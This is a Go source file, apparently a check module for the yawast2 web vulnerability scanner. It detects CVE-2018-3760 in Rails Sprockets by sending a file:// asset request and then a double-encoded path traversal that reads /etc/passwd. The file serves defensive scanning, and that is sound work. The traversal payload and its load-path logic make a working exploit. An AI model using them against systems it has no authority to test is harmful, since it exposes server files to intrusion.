package apps

import (
	"context"
	"net/http"
	"regexp"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/stack"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(Sprockets{}) }

const ruleSprockets = "app.sprockets.cve-2018-3760"

// sprocketsLoadPath is the first load path Sprockets' error lists for a
// file:// asset outside them.
var sprocketsLoadPath = regexp.MustCompile(`is no longer under a load path: (/[^,<\s&]+)`)

// Sprockets checks Rails' asset server for CVE-2018-3760 (Sprockets 3.7.1
// and earlier, 4.0.0.beta7 and earlier): where assets are compiled on
// request (development, and production with config.assets.compile on), a
// file:// asset name decoded twice climbs out of the load paths, reading
// any file, and running ERB files.
//
// It asks for /assets/file:%2f%2f/etc/passwd: the error naming the load
// paths shows assets are served live. It then asks for /etc/passwd from
// the first load path through %252e%252e segments: a passwd line is the
// finding. Two GET requests; reads only. Validated on Sprockets 3.7.1 and
// 3.7.2 (Rails 5.0.7) in test/labs/sprockets.
type Sprockets struct{}

func (Sprockets) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.sprockets",
		Name: "Rails Sprockets file read (CVE-2018-3760)",
		Description: "Asks Rails' asset server for a file:// asset: where it lists its load paths, reads /etc/passwd " +
			"from the first through %252e%252e segments. Reads only.",
		Phase:         engine.PhaseActive,
		Requires:      []engine.Requirement{stack.Needs(stack.Language, "ruby")},
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "rails", "ruby", "traversal", "disclosure"},
		Rules:         []string{ruleSprockets},
	}
}

func (Sprockets) Run(ctx context.Context, env *engine.Env) error {
	req, err := rawRequest(ctx, env, http.MethodGet, "/assets/file:%2f%2f/etc/passwd", "")
	if err != nil {
		return nil
	}
	probe, err := env.HTTP.Do(req)
	if err != nil {
		return nil
	}
	m := sprocketsLoadPath.FindSubmatch(probe.Body)
	if m == nil {
		return nil // assets aren't compiled on request (or not Sprockets)
	}
	loadPath := strings.TrimSuffix(string(m[1]), "/")
	depth := strings.Count(loadPath, "/") + 1
	p := "/assets/file:%2f%2f" + loadPath + "/" + strings.Repeat("%252e%252e/", depth) + "etc/passwd"
	req, err = rawRequest(ctx, env, http.MethodGet, p, "")
	if err != nil {
		return nil
	}
	ex, err := env.HTTP.Do(req)
	if err != nil {
		return nil
	}
	line := passwdLine.Find(ex.Body)
	if line == nil {
		return nil
	}
	ev := ex.Evidence()
	ev.Payload = p
	ev.Highlight = string(line)
	ev.Data = map[string]string{"load_path": loadPath,
		"shown": "/etc/passwd was served as an asset, climbing out of the load path " + loadPath}
	env.Emit(finding.Finding{RuleID: ruleSprockets, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: env.Target.Scheme + "://" + env.Target.Host + "/assets/", Method: http.MethodGet,
			Parameter: "asset", ParameterIn: "path"},
		Evidence: ev})
	return nil
}
